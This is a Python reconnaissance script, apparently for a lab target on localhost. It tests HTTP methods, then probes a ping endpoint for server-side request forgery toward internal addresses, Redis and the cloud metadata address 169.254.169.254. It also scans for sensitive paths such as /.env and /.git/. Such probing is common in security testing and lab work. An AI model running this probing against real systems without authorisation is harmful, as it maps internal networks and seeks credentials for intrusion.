import requests
import json
import base64
from urllib.parse import urlparse, urljoin

target = "http://127.0.0.1:4001"
print(f"[*] Target: {target}")

# Test known endpoints with different methods
endpoints = ["", "/api/status", "/api/ping"]
methods = ["GET", "POST", "PUT", "DELETE"]

print("\n[+] Testing HTTP Methods on Known Endpoints")
for ep in endpoints:
    full_url = urljoin(target, ep)
    for method in methods:
        try:
            if method == "GET":
                resp = requests.get(full_url, timeout=3)
            elif method == "POST":
                resp = requests.post(full_url, json={"host": "example.com"}, timeout=3)
            else:
                continue
            print(f"[{resp.status_code}] {method} {ep}")
            if ep == "/api/status":
                print(f"      Response: {resp.text[:200]}")
        except Exception as e:
            pass

# Test /api/ping with POST - check for SSRF capability
print("\n[+] Testing /api/ping endpoint (POST)")
payloads = [
    {"host": "127.0.0.1"},
    {"host": "localhost"},
    {"host": "example.com"},
    {"host": "http://127.0.0.1:6379"},  # Redis
]
for payload in payloads:
    try:
        resp = requests.post(f"{target}/api/ping", json=payload, timeout=5)
        print(f"[*] Host={payload['host']} -> {resp.status_code}")
        if "error" not in resp.text.lower() or "success" in resp.text.lower():
            print(f"    Response: {resp.text[:150]}")
    except Exception as e:
        print(f"    Error: {e}")

# Check for potential internal network access (diagnostic mode)
print("\n[+] Testing Internal Network Access")
test_hosts = [
    "169.254.169.254",  # AWS metadata
    "10.0.0.1",
    "172.16.0.1",
    "192.168.1.1",
]
for host in test_hosts:
    try:
        resp = requests.post(f"{target}/api/ping", json={"host": host}, timeout=5)
        if "success" in resp.text.lower() or resp.status_code == 200:
            print(f"[!] POSSIBLE SSRF: {host} -> Status {resp.status_code}")
    except Exception as e:
        pass

print("\n[+] Testing Common Path Discovery")
common_paths = [
    "/api/config", "/config.json", "/.git/", "/.env",
    "/api/admin", "/admin/api", "/api/debug", "/debug",
    "/api/internal", "/internal", "/actuator", "/api/exec",
]
for path in common_paths:
    try:
        resp = requests.get(urljoin(target, path), timeout=2)
        if resp.status_code == 200:
            print(f"[+] Found: {path} ({resp.status_code})")
            print(f"     Content-Type: {resp.headers.get('Content-Type')}")
    except Exception as e:
        pass

print("\n[*] Discovery complete!")

